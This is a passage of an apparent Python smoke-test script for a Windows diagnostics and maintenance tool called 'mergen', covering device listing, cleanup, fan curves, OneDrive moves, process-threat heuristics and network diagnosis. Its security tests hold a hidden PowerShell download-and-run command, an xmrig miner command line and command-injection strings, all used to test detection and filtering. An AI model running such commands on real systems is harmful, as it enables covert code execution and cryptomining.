                   "ams": {"title": "AMS Lite A", "humidity": None}, "tint": "#c4c4c4"}, f)
with open(os.path.join(bz_dir, "default.json"), "w", encoding="utf-8") as f:
    json.dump({"v": 1, "serial": "A1TEST0001"}, f)
bzp = {p_["serial"]: p_ for p_ in bz.printers()}
check("bediz: durum dosyaları okunur (default.json atlanır)", set(bzp) == {"A1TEST0001", "P1STEST002"})
check("bediz: taze dosya çevrimiçi, ilerleme ilerler",
      bzp["A1TEST0001"]["link"] == "online" and 40 <= bzp["A1TEST0001"]["progress"] <= 99
      and bzp["A1TEST0001"]["remaining"] in (60, 61))
check("bediz: eski savedAt çevrimdışı", bzp["P1STEST002"]["link"] == "offline" and bzp["P1STEST002"]["stale"])
check("bediz: bozuk / eski sürüm dosya yok sayılır", bz.parse({"v": 0, "serial": "x"}) is None and bz.parse(None) is None)
w.show_page("desk")
dkp = w.pages["desk"]
deadline = time.time() + 40
while dkp.data is None and time.time() < deadline:
    app.processEvents()
    time.sleep(0.05)
check("cihazlar sayfası doldu", dkp.data is not None and isinstance(dkp.data.get("external"), list))



def dev_ids():
    return {r.dev["id"] for r in dkp.rows.values() if r.dev}


check("cihazlar: her cihaz ve giriş için satır", dev_ids() == {d["id"] for d in dkp.data["external"]}
      and sum(k[0] == "port" for k in dkp.rows) == len(dkp.data["ports"]))
app.processEvents()
check("cihazlar: bilgisayar parçaları satır olarak", ("screen", None) in dkp.rows
      and {("internal", p_) for p_ in dk.INTERNAL_ICON if dkp.data["internal"].get(p_)} <= set(dkp.rows))
bodies_ = {}
for key_, row_ in list(dkp.rows.items()):
    row_.toggled.emit()
    app.processEvents()
    bodies_[key_] = dkp.current == key_ and row_.is_open and row_.body.count() > 0 \
        and sum(r.is_open for r in dkp.rows.values()) == 1
check("cihazlar: her satır açılır, aynı anda tek satır açık", bodies_ and all(bodies_.values()))
last_ = dkp.rows[dkp.current]
n_ = last_.body.count()
dkp._refresh_manual()
check("cihazlar: tazeleme açık satırı kapatmaz", dkp.rows.get(dkp.current) is last_ and last_.is_open
      and last_.body.count() == n_)
last_.toggled.emit()
check("cihazlar: ikinci tıklama kapatır", dkp.current is None and not last_.is_open and last_.body.count() == 0)
dkp.show_detail("screen", None)
dkp.on_hidden()
check("masa: gizlenince canlı parçalar durur", not dkp.live and not dkp.timer.isActive())
check("masa: ad süzgeci", (dkp.set_filter("zzzz-yok"), all(r.isHidden() for r in dkp.rows.values())
                                and not dkp.no_match.isHidden() and all(h.isHidden() for h, _k in dkp._heads))[1])
dkp.set_filter("")
check("cihazlar: süzgeç kalkınca satırlar döner", not any(r.isHidden() for r in dkp.rows.values()))
check("Clevo yazma çağrısı yalnızca klavye ışığında", "SetDCHU_Data" not in open(dk.__file__, encoding="utf-8").read())

# ---- masa: bediz, elle eklenenler, gizleme (düz satırlar; 3B ve şema çizimi kaldırıldı)
check("3B kalıntısı yok", not os.path.exists(os.path.join(ROOT, "mergen", "desk3d"))
      and not os.path.exists(os.path.join(ROOT, "mergen", "widgets", "scene3d.py"))
      and not os.path.exists(os.path.join(ROOT, "mergen", "widgets", "laptop3d.py")))
dkp.load()                                  # sayfa önceden yüklenmiş olabilir: bediz dosyalarıyla tazele
deadline = time.time() + 40
while (dkp._busy or not any(d["id"].startswith("bediz:") for d in dkp.data["external"])) \
        and time.time() < deadline:
    app.processEvents()
    time.sleep(0.05)
cards_ = dev_ids()
check("masa: bediz yazıcıları kart olarak", {"bediz:A1TEST0001", "bediz:P1STEST002"} <= cards_)
it_ = dk.add_manual_item("printer3d", "Elle P1S", "P1S")
dkp._refresh_manual()
mid_ = "manual:" + it_["id"]
check("masa: elle eklenen öğe listede", mid_ in dev_ids())
dkp.show_detail("device", next(d for d in dkp.data["external"] if d["id"] == mid_))
dkp.show_detail("device", next(d for d in dkp.data["external"] if d["id"] == "bediz:A1TEST0001"))
check("masa: 3B yazıcı ayrıntısı açılır", dkp.dlay.count() > 3)
dk.remove_manual_item(mid_)
dkp._refresh_manual()
check("masa: elle eklenen öğe kaldırılır", not prefs.get("desk_items")
      and mid_ not in dev_ids())
ext0_ = next((d for d in dkp.data["external"] if not d.get("manual")), None)
if ext0_:
    dkp._hide(ext0_)
    check("masa: cihaz gizlenir", ext0_["id"] in prefs.get("desk_hidden")
          and ext0_["id"] not in dev_ids())
dkp._reset_desk()
check("masa: sıfırla", not prefs.get("desk_hidden")
      and (not ext0_ or ext0_["id"] in dev_ids()))
sp_ = dk.row_specs({"external": [
    {"id": "a", "kind": "mouse", "name": "Fare", "connection": "bluetooth", "connected": True, "battery": 80},
    {"id": "b", "kind": "keyboard", "name": "Klavye", "connection": "bluetooth", "connected": False},
    {"id": "c", "kind": "speaker", "name": "Hoparlör", "connection": "usb", "connected": True, "problem": 28},
    {"id": "d", "kind": "optical", "name": "DVD", "connection": "usb", "connected": True}]})
check("cihazlar: bölümler ve durum noktaları", [(x[0], x[2], x[7]) for x in sp_] == [
    ("top", None, "ok"), ("input", "a", "ok"), ("input", "b", None), ("audio", "c", "warn"), ("others", "d", "ok")]
    and "%80" in sp_[1][6] and dk.row_specs({}) == [])
from mergen import glass as GL  # noqa: E402
gm_ = GL.GlassMenu("x")
gm_.addMenu("alt").addAction("a")
check("cam menü: alt menü de cam", isinstance(gm_.actions()[0].menu(), GL.GlassMenu) and not gm_.grab().isNull())
check("durum çubuğu ve başlık sayfayı izler", w.status is not None and dkp.info() and dkp.heading())
w.show_page("system")

w.search.setText("intel")
w.toggle_theme()
check("tema düğmesi açığa geçer", T.current_variant() == "mica_light" and prefs.get("theme") == "mica_light")
w.toggle_theme()
check("tema düğmesi koyuya döner", T.current_variant() == "mica")
m = w.build_prefs_menu()
check("tercihler menüsü", [a.text() for a in m.actions() if a.text()][:3] == ["Tema", "Vurgu rengi", "Dil"])

# tamga başlatıcısı tercih dosyasına ortak anahtar yazınca anında uygulanır
d = json.load(open(prefs.path, encoding="utf-8"))
d.update({"theme": "mica_light", "accent": "teal"})
with open(prefs.path, "w", encoding="utf-8") as f:
    json.dump(d, f)
os.utime(prefs.path, (1_000_000_000, 1_000_000_000))   # mtime kesin değişsin (0 olmasın)
tamga_sync._state["check"]()
check("tamga ortak ayarı alınır", T.current_variant() == "mica_light" and T.accent() == "#1fc7b6")

w.close()
app.processEvents()
monitor().stop()
check("pencere konumu kaydedilir", bool(json.load(open(prefs.path, encoding="utf-8")).get("window_geometry")))

print("tepsi + mini pencere (tepsi simgesi oluşturulmaz)")
from mergen import tray as TRY  # noqa: E402
from PyQt6.QtCore import Qt  # noqa: E402
check("tepsi simgesi çizilir", not TRY.tray_pixmap("62").isNull() and not TRY.tray_pixmap("100", True).isNull())
_rd = TRY.readings({"cpu": {"util": 10.0}, "mem": {"util": 50.0}, "gpus": [{"util": 3.0}, {"util": 7.0}]},
                   {"hardware": [{"type": "Cpu", "name": "X", "sensors": [
                       {"id": "/cpu/0/temperature/0", "name": "CPU Package", "type": "Temperature", "value": 66.0}]}]})
check("tepsi okumaları", _rd["cpu"] == 10.0 and _rd["gpu"] == 7.0 and _rd["cpu_t"] == 66.0 and _rd["fan"] is None)


class _FakeCtl:
    def show_window(self):
        pass


_ov = TRY.Overlay(_FakeCtl())
_ov.set_data(_rd)
check("mini pencere üstte ve çizilir", bool(_ov.windowFlags() & Qt.WindowType.WindowStaysOnTopHint)
      and not _ov.grab().isNull() and _ov.height() == 16 + 20 * len(_ov.lines()))
_ov.close()
check("tepsi denetleyicisi kurulmadı (smoke)", TRY.controller() is None)

import shutil  # noqa: E402
import time  # noqa: E402
import winreg  # noqa: E402

print("temizlik (yalnızca geçici klasördeki sahte dosyalar silinir)")
from mergen.collect import cleanup as CL  # noqa: E402
check("temizlik: ad parçaları", CL.tokens("ANSYS Inc") == {"ansys"} and "modrinth" in CL.tokens("ModrinthApp")
      and {"adobe", "dunamis"} <= CL.tokens("com.adobe.dunamis"))
_inf = CL.inf_info('[Version]\nClass=Net\nProvider=%Mfg%\nDriverVer=03/01/2024,1.2.3.4\n[Strings]\nMfg="Acme Corp"\n')
check("temizlik: .inf bilgisi", _inf == {"provider": "Acme Corp", "class": "Net", "date": "03/01/2024",
                                         "version": "1.2.3.4"})
check("temizlik: sürücü betiği yalnızca oemNN.inf", CL.driver_script(["oem12.inf", "x.inf; rm", "OEM3.INF"])
      == "pnputil.exe /delete-driver oem12.inf\npnputil.exe /delete-driver OEM3.INF")
_tmpd = tempfile.mkdtemp(prefix="mergen-clean-")
_old, _new = os.path.join(_tmpd, "a", "old.tmp"), os.path.join(_tmpd, "a", "new.tmp")
os.makedirs(os.path.dirname(_old))
for _f in (_old, _new):
    open(_f, "w").write("x" * 10)
os.utime(_old, (time.time() - 3 * 86400, time.time() - 3 * 86400))
check("temizlik: yalnızca 24 saatten eski dosya silinir", CL.delete_files([_old, _new], min_age=86400) == (10, 1)
      and os.path.exists(_new) and not os.path.exists(_old))

print("imza denetimi (ağ yok)")
from mergen.collect import signature as SG  # noqa: E402
_np = SG.check(os.path.join(os.environ.get("SystemRoot", r"C:\Windows"), "notepad.exe"))
check("imza: Windows dosyası imzalı (katalog dahil)", _np["status"] == "signed" and SG.is_microsoft(_np))
check("imza: imzasız dosya", SG.check(_new)["status"] in ("unsigned", "error"))
check("imza: olmayan dosya", SG.check(os.path.join(_tmpd, "yok.exe"))["status"] == "missing")

print("başlangıç (derin tarama, salt okunur)")
from mergen.collect import startup as STU  # noqa: E402
_deep = STU.collect(deep=True)
check("başlangıç: derin taramada gelişmiş konumlar", any(r.get("source") in ("winlogon", "driver", "service_win",
                                                                            "ifeo", "active_setup", "lsa")
                                                     for r in _deep))

print("süreç ayrıntıları (bu süreç; hiçbir şey sonlandırılmaz)")
from mergen.pages.procdetail import ProcDetailDialog  # noqa: E402
_pd = ProcDetailDialog(None, {"pid": os.getpid(), "name": "python.exe", "exe": sys.executable})
check("süreç ayrıntıları: pencere kurulur", not _pd.grab().isNull())
_pd.deleteLater()

print("kurallar (saf mantık; motor başlatılmaz, hiçbir eylem çalışmaz)")
from mergen import rules as RU  # noqa: E402
_r = {"id": "t", "when": {"type": "temp", "value": 85, "secs": 30, "below": 75}, "do": []}
_st = {}
_seq = []
for _v, _tt in ((80, 0), (86, 1), (90, 20), (88, 32), (78, 40), (74, 50)):
    _st["active"] = RU.condition(_r, {"cpu_t": _v, "now": _tt}, _st)      # motor gibi: etkinliği tut
    _seq.append(_st["active"])
check("kural: sıcaklık gecikme + histerezis", _seq == [False, False, False, True, True, False])
check("kural: uygulama koşulu", RU.condition({"when": {"type": "app", "value": "Game.exe; obs64.exe"}},
                                             {"procs": {"obs64.exe"}}, {}))
check("kural: pil / fiş", RU.condition({"when": {"type": "battery"}}, {"ac": False}, {})
      and not RU.condition({"when": {"type": "ac"}}, {"ac": None}, {}))
_c, _a = RU.describe({"when": {"type": "app", "value": "game.exe"}, "do": [{"type": "fan_max"}, {"type": "notify"}]})
check("kural: özet metni", "game.exe" in _c and len(_a) == 2)
check("kural motoru kurulmadı (smoke)", RU.engine(create=False) is None)

print("harici ekran (DDC/CI) — yalnızca okuma")
from mergen.collect import ddc as DDC  # noqa: E402
check("DDC: yalnızca parlaklık / kontrast yazılabilir", _raises(lambda: DDC.set_vcp("x", 0x60, 1), ValueError))

print("yazılım fan eğrisi (saf mantık; fan yazılmaz)")
from mergen.vendors import fancurve as FC  # noqa: E402
_auto = [[(40, 35), (60, 48), (80, 88), (100, 100)]]
check("eğri: ara değer", FC.interp([[40, 0], [80, 100]], 60) == 50 and FC.interp([[40, 10]], 20) == 10)
check("eğri: ofset = istenen − otomatik (5'e yukarı)", FC.wanted_offset([[40, 50], [80, 100]], _auto,
                                                                         [{"temp": 60}]) == 30)
check("eğri: otomatiğin altı istenemez", FC.wanted_offset([[40, 0], [80, 10]], _auto, [{"temp": 70}]) == 0)
check("eğri: sıcaklık yoksa yazma yok", FC.wanted_offset([[40, 0]], _auto, [{"temp": None}]) is None)
_h = FC.Hysteresis(0, down_secs=20)
check("eğri: artış hemen, azalış 20 sn sonra",
      [_h.step(w, tt) for w, tt in ((10, 0), (20, 3), (10, 6), (10, 15), (10, 27))] == [10, 20, None, None, 10])
check("eğri: noktalar doğrulanır", FC.clean_points([[90, 50], [40, 80], ["x", 1]]) == [[40, 80], [90, 80]]
      and FC.clean_points([[50, 50]]) == FC.DEFAULT_POINTS)
check("eğri: varsayılan otomatiğin üstünde", all(d >= FC.interp(_auto[0], c) for c, d in FC.boosted(_auto)))
check("eğri denetleyicisi çalışmıyor (smoke)", FC.controller(create=False) is None or not FC.controller(create=False).running)


class _FakeVendor:
    name = "fake"

    def __init__(self):
        self.calls = []
        self.data = {"fans": [{"name": "cpu", "temp": 70, "rpm": 3000, "duty": 50}]}

    def capabilities(self):
        return {"curves": _auto, "settable_fan_modes": [0, 1]}

    def read(self):
        return self.data

    def set_fan(self, mode, offset=0):
        self.calls.append((mode, offset))

    def fan_plan(self, mode, offset=0):
        return []


from mergen.vendors.fanguard import FanGuard  # noqa: E402
_fv = _FakeVendor()
_fg = FanGuard(_fv)
_fcc = FC.CurveController(_fg)
_fcc.timer.start()                     # start() tercih yazar ve okur; burada okuma elle verilir
_fcc._on_read(_fv.data)                # 70 °C: istenen eğri(70) − otomatik(70)
_want = FC.wanted_offset(_fcc.config()["points"], _auto, _fv.data["fans"])
check("eğri denetleyicisi: ofset güvenlik ağından yazılır", _fv.calls == [(0, _want)] and _fg.offset == _want)
_fcc.stop(restore=True)
check("eğri durunca otomatiğe döner", _fv.calls[-1] == (0, 0) and not _fg.active)

print("OneDrive (YALNIZCA sahte kayıt kökü HKCU\\Software\\mergen-test\\Explorer + geçici klasör)")
from mergen.winutil import onedrive as OD  # noqa: E402
_OBASE = r"Software\mergen-test\Explorer"
_prof = tempfile.mkdtemp(prefix="mergen-prof-")
_odr = os.path.join(_prof, "OneDrive")
os.makedirs(os.path.join(_odr, "Desktop", "a"))
os.makedirs(os.path.join(_odr, "Documents"))
open(os.path.join(_odr, "Desktop", "x.txt"), "w").write("hello")
open(os.path.join(_odr, "Desktop", "a", "y.bin"), "wb").write(os.urandom(3000))
open(os.path.join(_odr, "Documents", "d.txt"), "w").write("doc")
os.makedirs(os.path.join(_prof, "Documents"))
open(os.path.join(_prof, "Documents", "d.txt"), "w").write("farklı içerik")
with winreg.CreateKey(winreg.HKEY_CURRENT_USER, _OBASE + r"\User Shell Folders") as _k:
    winreg.SetValueEx(_k, "Desktop", 0, winreg.REG_EXPAND_SZ, r"%USERPROFILE%\OneDrive\Desktop")
    winreg.SetValueEx(_k, "Personal", 0, winreg.REG_EXPAND_SZ, r"%USERPROFILE%\OneDrive\Documents")
with winreg.CreateKey(winreg.HKEY_CURRENT_USER, _OBASE + r"\Shell Folders") as _k:
    winreg.SetValueEx(_k, "Desktop", 0, winreg.REG_SZ, os.path.join(_odr, "Desktop"))
_octx = OD.Ctx(base=_OBASE, profile=_prof, roots=[_odr], undo_path=os.path.join(_prof, "undo.json"))
check("OneDrive: sahte kök test kipinde", _octx.test)
_opl = {p["key"]: p for p in OD.plan(_octx, {"desktop", "documents"})}
check("OneDrive: çakışmada durur", "conflicts" in _opl["documents"]["blocked"])
check("OneDrive: kaldırma engelli (klasörler OneDrive'da)", OD.removal_check(_octx).get("folders_in_onedrive"))
_om = OD.move(_octx, _opl["desktop"])
check("OneDrive: kopyala → doğrula → yol değişir", _om["ok"]
      and os.path.exists(os.path.join(_prof, "Desktop", "a", "y.bin"))
      and OD.folders(_octx)[0]["raw"] == r"%USERPROFILE%\Desktop")
check("OneDrive: kaynak dosyalar yerinde (varsayılan)", os.path.exists(os.path.join(_odr, "Desktop", "x.txt")))
check("OneDrive: engelli klasör taşınmaz", not OD.move(_octx, _opl["documents"])["ok"]
      and open(os.path.join(_prof, "Documents", "d.txt"), encoding="utf-8").read() == "farklı içerik")
check("OneDrive: kayıt defteri geri alınır", OD.undo_registry(_octx) == 2
      and OD.folders(_octx)[0]["raw"] == r"%USERPROFILE%\OneDrive\Desktop")
for _sub in (r"\User Shell Folders", r"\Shell Folders", ""):
    try:
        winreg.DeleteKey(winreg.HKEY_CURRENT_USER, _OBASE + _sub)
    except OSError:
        pass
shutil.rmtree(_prof, ignore_errors=True)
shutil.rmtree(_tmpd, ignore_errors=True)

print("teşhis (saf mantık + salt okunur; hiçbir süreç sonlandırılmaz, tarama / kurulum / silme başlatılmaz)")
from mergen.collect import bundles as BU  # noqa: E402
from mergen.collect import doctor as DR  # noqa: E402
from mergen.collect import security as SEC  # noqa: E402
from mergen.collect import upgrade as UP  # noqa: E402
_sd = {"temp": [os.path.normcase(r"C:\Users\u\AppData\Local\Temp")], "downloads": [os.path.normcase(r"C:\Users\u\Downloads")],
       "roaming_root": [os.path.normcase(r"C:\Users\u\AppData\Roaming")]}
_sc, _r = SEC.evaluate({"name": "xmrig.exe", "exe": r"C:\Users\u\AppData\Local\Temp\x\xmrig.exe",
                        "cmdline": "xmrig.exe -o stratum+tcp://pool.example:3333 --donate-level 1"},
                       {"status": "unsigned"}, [("1.2.3.4", 3333)], {"cpu": 90, "gpu": 0, "window": False}, _sd)
_codes = {c for c, _w, _t in _r}
check("madenci: ad + komut + havuz portu + konum", {"miner_name", "miner_cmd", "pool_port", "location"} <= _codes
      and SEC.level(_sc) == "high")
_sc, _r = SEC.evaluate({"name": "svchost.exe", "exe": r"C:\Users\u\AppData\Roaming\svchost.exe", "cmdline": ""},
                       {"status": "unsigned"}, (), {}, _sd)
check("sistem adı yanlış klasörde = şüpheli", "masquerade" in {c for c, _w, _t in _r} and SEC.level(_sc) == "high")
check("benzer ad yakalanır", SEC.lookalike("svch0st.exe") == "svchost.exe" and SEC.lookalike("scvhost.exe") ==
      "svchost.exe" and SEC.lookalike("chrome.exe") is None and SEC.lookalike("svchost.exe") is None)
_sc, _r = SEC.evaluate({"name": "svchost.exe", "exe": os.path.join(SEC.SYS32, "svchost.exe"), "cmdline": ""},
                       {"status": "signed", "signer": "Microsoft Windows"}, (), {"cpu": 50, "window": False}, _sd)
check("gerçek svchost temiz", _sc == 0)
_sc, _r = SEC.evaluate({"name": "wmiprvse.exe", "exe": os.path.join(SEC.SYS32, "wbem", "WmiPrvSE.exe"), "cmdline": ""},
                       {"status": "signed", "signer": "Microsoft Windows"}, (), {}, _sd)
check("wbem\\WmiPrvSE temiz", _sc == 0)
_sc, _r = SEC.evaluate({"name": "tool.exe", "exe": r"C:\Users\u\Downloads\tool.exe", "cmdline": ""},
                       {"status": "signed", "signer": "Some Vendor"}, (), {}, _sd)
check("imzalı programın yalnızca konum belirtisi sayılmaz", _sc == 0)
_sc, _r = SEC.evaluate({"name": "powershell.exe", "exe": os.path.join(SEC.SYS32, "powershell.exe"),
                        "cmdline": "powershell -w hidden -c iex (New-Object Net.WebClient).DownloadString('http://x')"},
                       {"status": "signed", "signer": "Microsoft Windows"}, (), {}, _sd)
check("gizli indir-çalıştır betiği", "script" in {c for c, _w, _t in _r})
_sc, _r = SEC.evaluate({"name": "game.exe", "exe": r"D:\Games\game.exe", "cmdline": ""}, {"status": "unsigned"},
                       (), {"gpu": 95, "window": True}, _sd)
check("pencereli oyunun ekran kartı kullanımı şüpheli değil", SEC.level(_sc) in ("", "low"))
check("konum türü", SEC.location_kind(r"C:\Users\u\AppData\Roaming\a.exe", _sd) == "roaming_root"
      and SEC.location_kind(r"C:\Users\u\AppData\Roaming\Vendor\a.exe", _sd) == "")
_g = SEC.group_by_name([{"pid": 1, "name": "a.exe", "cpu": 10, "gpu": 5, "mem": 10, "io": 1, "window": False},
                        {"pid": 2, "name": "A.exe", "cpu": 20, "gpu": 30, "mem": 5, "io": 2, "window": True}])
check("aynı adlılar toplanır", len(_g) == 1 and _g[0]["cpu"] == 30 and _g[0]["gpu"] == 30 and _g[0]["window"])
check("Defender komutu dosya yoksa kurulmaz", SEC.defender_cmd("file", os.path.join(TMP, "yok.exe")) is None)

_slots = {"slots": [{"name": "J_SSD1", "used_by": None, "gen": 3, "lanes": 4, "guess": True, "via": "pch", "gbs": 3.9,
                     "sata": False},
                    {"name": "J_SSD2", "used_by": "Disk", "gen": 4, "lanes": 4, "guess": False, "via": "cpu", "gbs": 7.9,
                     "sata": False}], "external": ["TBT Type C"], "tb": True}
_disks = [{"name": "Disk", "media": "SSD", "bus": "NVMe", "size": 512e9, "health": 0}]
_st = UP.storage_advice(_slots, _disks, 430e9, True)
check("yükseltme: boş yuvaya NVMe PCIe 3.0 x4 önerilir", any("PCIe 3.0 x4" in r["spec"] and "J_SSD1" in r["title"]
                                                             for r in _st["recs"]))
check("yükseltme: Thunderbolt kutusu", any("Thunderbolt" in r["spec"] for r in _st["recs"]))
_full = {"slots": [dict(_slots["slots"][1])], "external": [], "tb": False}
check("yükseltme: boş yuva yoksa değiştir önerisi", any(r["spec"].startswith("M.2 2280 NVMe PCIe 4.0")
                                                       for r in UP.storage_advice(_full, _disks, 100e9, True)["recs"]))
_hdd = UP.storage_advice({"slots": [], "external": [], "tb": False},
                         [{"name": "HDD", "media": "HDD", "bus": "SATA", "size": 1e12}], 200e9, False)
check("yükseltme: HDD → SSD ilk öneri", "SSD" in _hdd["recs"][0]["spec"])
check("önerilen boyut", UP.suggest_size(430e9, 512e9) == 1 and UP.suggest_size(1.5e12) == 4)
_GB = 1024 ** 3
_one = [{"size": 8 * _GB, "type": "DDR4", "form": "SO-DIMM", "speed": 3200, "part": "X", "locator": "A"}]
_m = UP.memory_advice(_one, 2, 32 * _GB, True)
check("bellek: tek modülde aynısından ekle (çift kanal)", "DDR4 SO-DIMM 3200 MT/s, 8 GB" in _m["recs"][0]["spec"])
_m = UP.memory_advice(_one * 2, 2, 32 * _GB, True)
check("bellek: yuvalar doluysa 2 × 16 GB kit", any("2 × 16 GB kit" in r["spec"] for r in _m["recs"]))
_m = UP.memory_advice([dict(_one[0], type="LPDDR5")], 0, 0, True)
check("bellek: LPDDR lehimli", len(_m["recs"]) == 1 and not _m["recs"][0]["spec"])

check("paket bulunur", "Git.Git" in BU.find("dev") and BU.find("7-zip") == ["7zip.7zip"] and BU.find("yok") == [])
check("paket kimlikleri geçerli ve tekil",
      all(BU.ID_RE.fullmatch(a["id"]) for b in BU.bundles() for a in b["apps"]))
check("kurulum satırı geçersiz kimliği atar", "calc" not in BU.install_line(["Git.Git", "x & calc"]))
from mergen.winutil import engine as _we  # noqa: E402
_wids = {(v.get("winget") or "").lower() for v in _we.load("applications").values()}
check("paket kimlikleri WinUtil listesinde", all(a["id"].lower() in _wids for b in BU.bundles() for a in b["apps"]))

_f = DR.check_security({"defender": {"realtime": False, "av": False}, "products": [], "firewall": {"Public": False},
                        "uac": False, "threats": []})
check("check-up: koruma kapalı kritik, duvar / UAC uyarı",
      {f["id"]: f["sev"] for f in _f} == {"av_off": "crit", "fw_off": "warn", "uac_off": "warn"})
_f = DR.check_suspicious([{"name": "xmrig.exe", "level": "high", "codes": ["miner_name"], "reasons": ["r"]}])
check("check-up: madenci kritik", _f[0]["id"] == "miner" and _f[0]["sev"] == "crit")
_f = DR.check_hogs({"procs": [{"pid": 9, "name": "x.exe", "cpu": 60, "gpu": 0, "mem": 1, "io": 0, "window": False}]})
check("check-up: arka planda kaynak yiyen uyarı", any(f["id"] == "hog_x.exe" for f in _f))
check("puan", DR.score([{"sev": "crit"}, {"sev": "warn"}, {"sev": "ok"}]) == 67)

code_, out_ = cli_run(["install", "basic", "--include-installed"])
check("cli install --yes olmadan kurmaz", code_ == NEEDS_YES and "Google.Chrome" in out_)
code_, out_ = cli_run(["install", "olmayan-paket", "--yes"])
check("cli install bilinmeyen paket", code_ == 2)
code_, out_ = cli_run(["defender-scan", "quick"])
check("cli defender-scan --yes olmadan taramaz", code_ in (NEEDS_YES, 1))
code_, out_ = cli_run(["bundles", "--json"])
check("cli bundles", code_ == 0 and json.loads(out_)[0]["key"] == "basic")
check("mcp IT araçları", {"checkup", "suspicious_processes", "resource_hogs", "upgrade_advice", "install_programs",
                          "defender_scan", "cleanup_run"} <= {x["name"] for x in mcp.tool_list()})
_inst = {x["name"]: x for x in mcp.tool_list()}
check("mcp kurulum / silme yazma aracı", _inst["install_programs"]["annotations"]["destructiveHint"]
      and _inst["cleanup_run"]["annotations"]["destructiveHint"] and _inst["checkup"]["annotations"]["readOnlyHint"])

w.show_page("doctor")
_dp = w.pages["doctor"]
_ut = _dp.tab("upgrade")
for _ in range(300):
    app.processEvents()
    if _ut.loaded:
        break
    time.sleep(0.05)
check("teşhis: yükseltme alt sekmesi dolar", _ut.loaded and any(r["kind"] == "rec" for r in _ut.table.rows()))
_it = _dp.tab("install")
check("teşhis: hızlı kurulumda hiçbir şey seçili gelmez", _it._ids() == [])
w.show_page("system")

print("internet (saf mantık; ağa istek gönderilmez, ayar değişmez)")
from mergen import netwatch as NW  # noqa: E402
from mergen.collect import netdiag as ND  # noqa: E402
from mergen.collect import netinfo as NI  # noqa: E402
from mergen.collect import netprobe as NP  # noqa: E402
from mergen.collect import netview as NV  # noqa: E402
from mergen.collect import wlan as WL  # noqa: E402


def _nad(**kw):
    a = {"name": "Wi-Fi", "desc": "Wi-Fi 6", "wifi": True, "virtual": False, "vpn": False, "connected": True, "disabled": False,
         "error": 0, "primary": True, "ipv4": ["192.168.5.20"], "gateway": "192.168.5.1", "dns": ["192.168.5.1"], "dhcp": True,
         "speed": 866e6}
    return dict(a, **kw)


def _nd(a=None, up=True, **kw):
    """Sağlıklı bir ölçüm; kw ile bozulur."""
    a = _nad() if a is None else a
    good = {"sent": 20, "got": 20, "loss": 0, "min": 2, "avg": 4.0, "max": 9, "jitter": 1.0}
    dead = dict(good, got=0, loss=100, avg=None, max=None, min=None, jitter=None)
    d = dict(ND.blank(), adapters=[a], primary=a, wifi={"rssi_dbm": -50, "band": "5 GHz"}, ap={}, gateway="192.168.5.1",
             gw_mac="aa:bb:cc:00:00:01", gw_ping=good, net_ping={"1.1.1.1": dict(good, avg=20.0) if up else dead},
             net_tcp={"1.1.1.1": 20.0 if up else None}, isp="8.0.0.1" if up else None,
             dns=[{"server": "192.168.5.1", "ok": True, "ms": 9, "error": None}], dns_public={"ok": True},
             web={"status": 200, "ok": True, "location": ""} if up else None, https=200 if up else None)
    d["_good"], d["_dead"] = good, dead
    return dict(d, **kw)


_v = ND.verdict(_nd())
check("sağlıklı bağlantı", _v["state"] == "ok" and all(c["state"] == "ok" for c in _v["chain"]) and not _v["findings"])


def _brk(name, d, link, fid):
    v = ND.verdict(d)
    st = {c["key"]: c["state"] for c in v["chain"]}
    after = ND.LINKS[ND.LINKS.index(link) + 1:]
    check("kopuk: " + name, v["state"] == "down" and v["broken"] == link and st[link] == "bad" and
          all(st[k] == "skip" for k in after) and any(f["id"] == fid and f["fix"] for f in v["findings"]))


_dead = _nd()["_dead"]
_off = _nad(connected=False, primary=False, ipv4=[], gateway=None, dns=[])
_brk("ağ kartı yok", dict(_nd(), adapters=[], primary=None), "pc", "no_adapter")
_brk("ağ kartı kapatılmış", dict(_nd(), adapters=[dict(_off, disabled=True)], primary=None), "pc", "disabled")
_brk("Wi-Fi kapalı", dict(_nd(), adapters=[_off], primary=None, radio_off=True), "link", "radio")
_brk("hiçbir ağa bağlı değil", dict(_nd(), adapters=[_off], primary=None), "link", "no_link")
_brk("router IP vermedi", dict(_nd(up=False), adapters=[dict(_off, connected=True, ipv4=["169.254.3.3"])], primary=None), "ip", "no_ip")
_brk("elle IP yanlış", dict(_nd(up=False), adapters=[dict(_off, connected=True, dhcp=False)], primary=None), "ip", "static")
_brk("router cevap vermiyor", _nd(up=False, gw_mac=None, gw_ping=_dead), "router", "router_dead")
_brk("modeme ulaşılamıyor", _nd(up=False, modem="192.168.1.1", modem_ping=_dead), "modem", "modem_dead")
_brk("hat kopuk (modem sağlam)", _nd(up=False, modem="192.168.1.1", modem_ping=_nd()["_good"]), "isp", "line_down")
_brk("hat kopuk (tek kutu)", _nd(up=False), "isp", "line_down")
_brk("sorun operatörde", _nd(up=False, isp="100.69.0.1"), "internet", "isp_core")
_brk("DNS çalışmıyor", _nd(dns=[{"server": "192.168.5.1", "ok": False, "ms": None, "error": "timeout"}]), "dns", "dns_dead")
_brk("DNS ayarı yok", _nd(dns=[]), "dns", "dns_none")
_brk("giriş sayfası", _nd(web={"status": 302, "ok": False, "location": "http://portal/"}, https=None), "web", "portal")
_brk("web engelli", _nd(web=None, https=None), "web", "web_blocked")
check("ping'i kapatan ağda TCP yeter", ND.verdict(_nd(net_ping={"1.1.1.1": _dead}, gw_ping=_dead))["state"] == "ok")
_loss = dict(_nd()["_good"], loss=20, got=16)
check("ev içi kayıp ile hat kaybı ayrılır",
      "lan_loss" in {f["id"] for f in ND.verdict(_nd(gw_ping=_loss, net_ping={"1.1.1.1": _loss}))["findings"]} and
      {f["id"] for f in ND.verdict(_nd(net_ping={"1.1.1.1": _loss}))["findings"]} == {"wan_loss"})
check("zayıf sinyal = sorunlu", ND.verdict(_nd(wifi={"rssi_dbm": -82, "band": "5 GHz"}))["state"] == "slow")
check("CGNAT ve çift NAT bilgi olarak", {f["id"]: f["sev"] for f in ND.verdict(_nd(
    modem="192.168.1.1", modem_ping=_nd()["_good"], hops=[{"hop": 3, "ip": "100.64.1.1", "ms": 5}]))["findings"]} ==
    {"cgnat": "info", "double_nat": "info"})
check("bozuk vekil sunucu", "proxy" in {f["id"] for f in ND.verdict(_nd(proxy="127.0.0.1:1", proxy_ok=False))["findings"]})
check("yol: ev içi duraklar", NI.local_hops([{"ip": "192.168.68.1"}, {"ip": "192.168.1.1"}, {"ip": "100.69.1.1"},
                                              {"ip": "10.0.0.1"}]) == ["192.168.68.1", "192.168.1.1"])

